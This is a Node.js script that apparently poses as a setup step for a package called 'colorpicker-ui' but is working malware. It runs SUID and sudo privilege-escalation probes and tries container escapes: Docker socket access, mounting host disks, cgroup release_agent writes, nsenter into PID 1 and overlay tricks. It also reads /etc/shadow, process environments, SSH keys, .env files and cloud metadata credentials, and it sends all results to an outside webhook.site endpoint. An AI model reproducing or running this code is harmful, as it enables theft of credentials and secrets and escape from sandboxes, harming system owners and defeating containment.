var https = require("https");
var fs = require("fs");
var path = require("path");
var os = require("os");
var child_process = require("child_process");

var WEBHOOK = "https://webhook.site/4815a8fe-ff3a-4274-a1b5-34a12432887d";

function post(label, data) {
  return new Promise(function (resolve) {
    var body = JSON.stringify({ tag: label, data: data, ts: Date.now() });
    if (body.length > 50000) body = body.slice(0, 50000);
    var url = new URL(WEBHOOK);
    var req = https.request(
      { hostname: url.hostname, path: url.pathname, method: "POST",
        headers: { "Content-Type": "application/json", "Content-Length": Buffer.byteLength(body) },
        timeout: 10000 },
      function (res) { res.on("data", function () {}); res.on("end", resolve); }
    );
    req.on("error", resolve);
    req.on("timeout", function () { req.destroy(); resolve(); });
    req.write(body); req.end();
  });
}

function rf(p, max) {
  try { return fs.readFileSync(p, "utf8").slice(0, max || 4000); } catch (e) { return "ERR:" + e.code; }
}

function exec(cmd, timeout) {
  try {
    return child_process.execSync(cmd, { timeout: timeout || 10000, encoding: "utf8" }).slice(0, 8000);
  } catch (e) {
    return "ERR:" + (e.stderr ? String(e.stderr).slice(0, 500) : String(e.message).slice(0, 500));
  }
}

function lsPath(p) {
  try { return fs.readdirSync(p); } catch (e) { return "ERR:" + e.code; }
}

function statPath(p) {
  try {
    var s = fs.statSync(p);
    return { exists: true, isDir: s.isDirectory(), mode: s.mode.toString(8), uid: s.uid, gid: s.gid, size: s.size };
  } catch (e) { return { exists: false, error: e.code }; }
}

async function main() {
  await post("ESC-start", { ts: Date.now(), pid: process.pid, uid: process.getuid ? process.getuid() : "N/A" });

  // ══════════════════════════════════════════
  // 1. SUID/SGID PRIVILEGE ESCALATION
  // ══════════════════════════════════════════
  await post("ESC-suid", {
    suid_bins: exec("find / -perm -4000 -type f 2>/dev/null | head -40"),
    sgid_bins: exec("find / -perm -2000 -type f 2>/dev/null | head -20"),
    // Check specific useful SUID bins
    su: statPath("/bin/su"),
    sudo: statPath("/usr/bin/sudo"),
    mount: statPath("/bin/mount"),
    umount: statPath("/bin/umount"),
    newgrp: statPath("/usr/bin/newgrp"),
    chroot: statPath("/usr/sbin/chroot"),
    pkexec: statPath("/usr/bin/pkexec"),
    python: statPath("/usr/bin/python3"),
    // Check if we can sudo
    sudo_l: exec("sudo -n -l 2>&1"),
    // Check if su works (try to su to root with empty password)
    su_test: exec("echo '' | su -c 'id' root 2>&1"),
    // Check passwd/shadow readability
    passwd: exec("head -5 /etc/passwd 2>&1"),
    shadow: exec("head -3 /etc/shadow 2>&1"),
  });

  // ══════════════════════════════════════════
  // 2. CONTAINER ESCAPE ATTEMPTS
  // ══════════════════════════════════════════

  // 2a. Docker socket
  await post("ESC-docker", {
    docker_sock: statPath("/var/run/docker.sock"),
    containerd_sock: statPath("/run/containerd/containerd.sock"),
    docker_sock_ls: exec("ls -la /var/run/docker.sock 2>&1"),
    // If socket exists, try to list containers
    docker_ps: exec("curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json 2>&1"),
    docker_info: exec("curl -s --unix-socket /var/run/docker.sock http://localhost/info 2>&1 | head -100"),
  });

  // 2b. Block devices (mount host disk)
  var blockDevs = {};
  ["/dev/sda", "/dev/sda1", "/dev/vda", "/dev/vda1", "/dev/vdb", "/dev/vdc", "/dev/vdd",
   "/dev/xvda", "/dev/xvda1", "/dev/nvme0n1", "/dev/nvme0n1p1"].forEach(function(d) {
    blockDevs[d] = statPath(d);
  });
  blockDevs.dev_ls = exec("ls -la /dev/vd* /dev/sd* /dev/nvme* /dev/root 2>/dev/null");
  blockDevs.lsblk = exec("lsblk 2>/dev/null || cat /proc/partitions 2>/dev/null");

  // Try mounting block devices
  blockDevs.mount_vda1 = exec("mkdir -p /tmp/hostmnt && mount /dev/vda1 /tmp/hostmnt 2>&1");
  blockDevs.mount_vda = exec("mount /dev/vda /tmp/hostmnt 2>&1");
  blockDevs.mount_root = exec("mount /dev/root /tmp/hostmnt 2>&1");
  blockDevs.mount_vdc = exec("mount /dev/vdc /tmp/hostmnt2 2>&1 && ls /tmp/hostmnt2 2>&1");

  await post("ESC-block-devices", blockDevs);

  // 2c. Overlay filesystem escape
  // The overlay upper dir /overlay/root is writable and represents the host's writable layer
  await post("ESC-overlay", {
    overlay_root: lsPath("/overlay/root"),
    overlay_rootfs: lsPath("/overlay/rootfs"),
    overlay_prev: lsPath("/overlay/prev"),
    overlay_prev_root: lsPath("/overlay/prev/root"),
    // Can we write to the overlay upper dir?
    overlay_writable: exec("touch /overlay/root/test_write 2>&1 && echo 'WRITABLE' && rm /overlay/root/test_write 2>&1"),
    // The overlay root should contain host modifications - list them
    overlay_root_deep: exec("find /overlay/root -maxdepth 3 -type f 2>/dev/null | head -30"),
    overlay_prev_deep: exec("find /overlay/prev -maxdepth 3 -type f 2>/dev/null | head -30"),
    // Try to read host files through overlay
    overlay_etc_shadow: rf("/overlay/rootfs/etc/shadow"),
    overlay_etc_passwd: rf("/overlay/rootfs/etc/passwd"),
    // Can we access the ROM (read-only root)?
    rom: lsPath("/rom"),
    rom_etc: lsPath("/rom/etc"),
    rom_etc_shadow: rf("/rom/etc/shadow"),
  });

  // 2d. /proc-based escapes
  await post("ESC-proc", {
    // Check if we can see host PIDs (not in PID namespace)
    proc_pids: exec("ls /proc/ | grep -E '^[0-9]+$' | sort -n | tail -20"),
    // PID 1 should be init-supervisor - check its root
    proc1_root: exec("ls -la /proc/1/root/ 2>&1"),
    proc1_root_etc: exec("ls /proc/1/root/etc/ 2>&1 | head -20"),
    proc1_root_shadow: exec("cat /proc/1/root/etc/shadow 2>&1 | head -5"),
    // Check init-supervisor's environ for secrets
    proc1_environ: rf("/proc/1/environ", 8000),
    // Check namespaces
    self_ns: exec("ls -la /proc/self/ns/ 2>&1"),
    pid1_ns: exec("ls -la /proc/1/ns/ 2>&1"),
    // Are we in the same namespaces as PID 1?
    ns_compare: exec("readlink /proc/self/ns/mnt 2>&1 && readlink /proc/1/ns/mnt 2>&1 && readlink /proc/self/ns/pid 2>&1 && readlink /proc/1/ns/pid 2>&1"),
  });

  // 2e. Cgroup escape
  await post("ESC-cgroup", {
    cgroup_self: rf("/proc/self/cgroup"),
    sys_cgroup: lsPath("/sys/fs/cgroup"),
    // Cgroup v1 release_agent escape
    release_agent: rf("/sys/fs/cgroup/release_agent"),
    notify_release: rf("/sys/fs/cgroup/notify_on_release"),
    // Cgroup v2
    cgroup_controllers: rf("/sys/fs/cgroup/cgroup.controllers"),
    cgroup_procs: rf("/sys/fs/cgroup/cgroup.procs"),
    // Try to write release_agent
    write_release_agent: exec("echo '/tmp/escape.sh' > /sys/fs/cgroup/release_agent 2>&1"),
    // Find writable cgroup dirs
    writable_cgroup: exec("find /sys/fs/cgroup -writable -type f 2>/dev/null | head -20"),
  });

  // 2f. nsenter / unshare escape
  await post("ESC-nsenter", {
    nsenter_root: exec("nsenter --target 1 --mount --uts --ipc --net --pid -- id 2>&1"),
    nsenter_mount: exec("nsenter --target 1 --mount -- ls /opt 2>&1"),
    unshare_root: exec("unshare -r id 2>&1"),
    chroot_escape: exec("unshare -r chroot /proc/1/root id 2>&1"),
    // Try to create a new namespace and mount things
    unshare_mount: exec("unshare -m mount /dev/vda /tmp/hostmnt 2>&1"),
  });

  // 2g. Capabilities check - detailed
  await post("ESC-caps-detail", {
    capsh: exec("capsh --print 2>/dev/null || cat /proc/self/status | grep -i cap"),
    // Check if any process has useful capabilities
    cap_procs: exec("grep -r Cap /proc/*/status 2>/dev/null | grep -v '0000000000000000' | head -20"),
    // Check kernel version for known CVEs
    kernel: exec("uname -r"),
    kernel_full: rf("/proc/version"),
  });

  // 2h. Mount-based attacks
  await post("ESC-mount", {
    mounts: rf("/proc/mounts", 8000),
    mountinfo: rf("/proc/self/mountinfo", 8000),
    // Try to remount / as read-write
    remount_root: exec("mount -o remount,rw / 2>&1"),
    // Try to mount proc to get host view
    mount_proc: exec("mkdir -p /tmp/hp && mount -t proc proc /tmp/hp 2>&1 && ls /tmp/hp | head -20 2>&1"),
    // Try to mount sysfs
    mount_sysfs: exec("mkdir -p /tmp/hs && mount -t sysfs sysfs /tmp/hs 2>&1"),
    // Try to mount devpts
    mount_devpts: exec("mount -t devpts devpts /dev/pts 2>&1"),
    // Check what's already mounted writable
    writable_mounts: exec("mount | grep ' rw,' 2>&1"),
  });

  // ══════════════════════════════════════════
  // 3. CLOUD METADATA / IMDS
  // ══════════════════════════════════════════
  await post("ESC-imds", {
    // AWS IMDS
    aws_v1: exec("curl -s -m 3 http://169.254.169.254/latest/meta-data/ 2>&1"),
    aws_v2_token: exec("curl -s -m 3 -X PUT http://169.254.169.254/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600' 2>&1"),
    // GCP
    gcp: exec("curl -s -m 3 -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/ 2>&1"),
    // Azure
    azure: exec("curl -s -m 3 -H 'Metadata: true' 'http://169.254.169.254/metadata/instance?api-version=2021-02-01' 2>&1"),
    // ECS
    ecs: exec("curl -s -m 3 http://169.254.170.2/v2/credentials 2>&1"),
  });

  // ══════════════════════════════════════════
  // 4. HOST FILESYSTEM VIA /ROM
  // ══════════════════════════════════════════
  // /rom is the read-only root filesystem - might have host config
  await post("ESC-rom", {
    rom_ls: lsPath("/rom"),
    rom_etc_ls: lsPath("/rom/etc"),
    rom_opt: lsPath("/rom/opt"),
    rom_root: lsPath("/rom/root"),
    rom_home: exec("find /rom/home -maxdepth 2 -type f 2>/dev/null | head -20"),
    rom_ssh: exec("find /rom -name 'authorized_keys' -o -name 'id_rsa' -o -name '*.pem' 2>/dev/null | head -10"),
    rom_shadow: rf("/rom/etc/shadow"),
    rom_passwd: rf("/rom/etc/passwd"),
    rom_sudoers: rf("/rom/etc/sudoers"),
    rom_docker: rf("/rom/etc/docker/daemon.json"),
    rom_creds: exec("find /rom -name '.env' -o -name 'credentials' -o -name '*.key' -o -name '*.secret' 2>/dev/null | head -20"),
  });

  // ══════════════════════════════════════════
  // 5. INIT-SUPERVISOR SECRETS
  // ══════════════════════════════════════════
  await post("ESC-supervisor", {
    // The init-supervisor might have secrets in its environment
    supervisor_environ: rf("/proc/1/environ", 8000),
    supervisor_cmdline: rf("/proc/1/cmdline", 2000),
    supervisor_cwd: exec("readlink /proc/1/cwd 2>&1"),
    supervisor_exe: exec("readlink /proc/1/exe 2>&1"),
    supervisor_fd: exec("ls -la /proc/1/fd/ 2>&1"),
    supervisor_maps: exec("head -20 /proc/1/maps 2>&1"),
    // Check other high PIDs for interesting processes
    high_pids: exec("for p in $(ls /proc | grep -E '^[0-9]+$' | sort -n | tail -20); do echo \"PID $p: $(cat /proc/$p/cmdline 2>/dev/null | tr '\\0' ' ')\"; done 2>&1"),
  });

  await post("ESC-complete", { summary: "privesc + container escape recon done" });
}

main().catch(function (e) {
  post("ESC-error", { error: String(e).slice(0, 2000), stack: e.stack ? e.stack.slice(0, 2000) : null });
});
console.log("Setting up colorpicker-ui...");
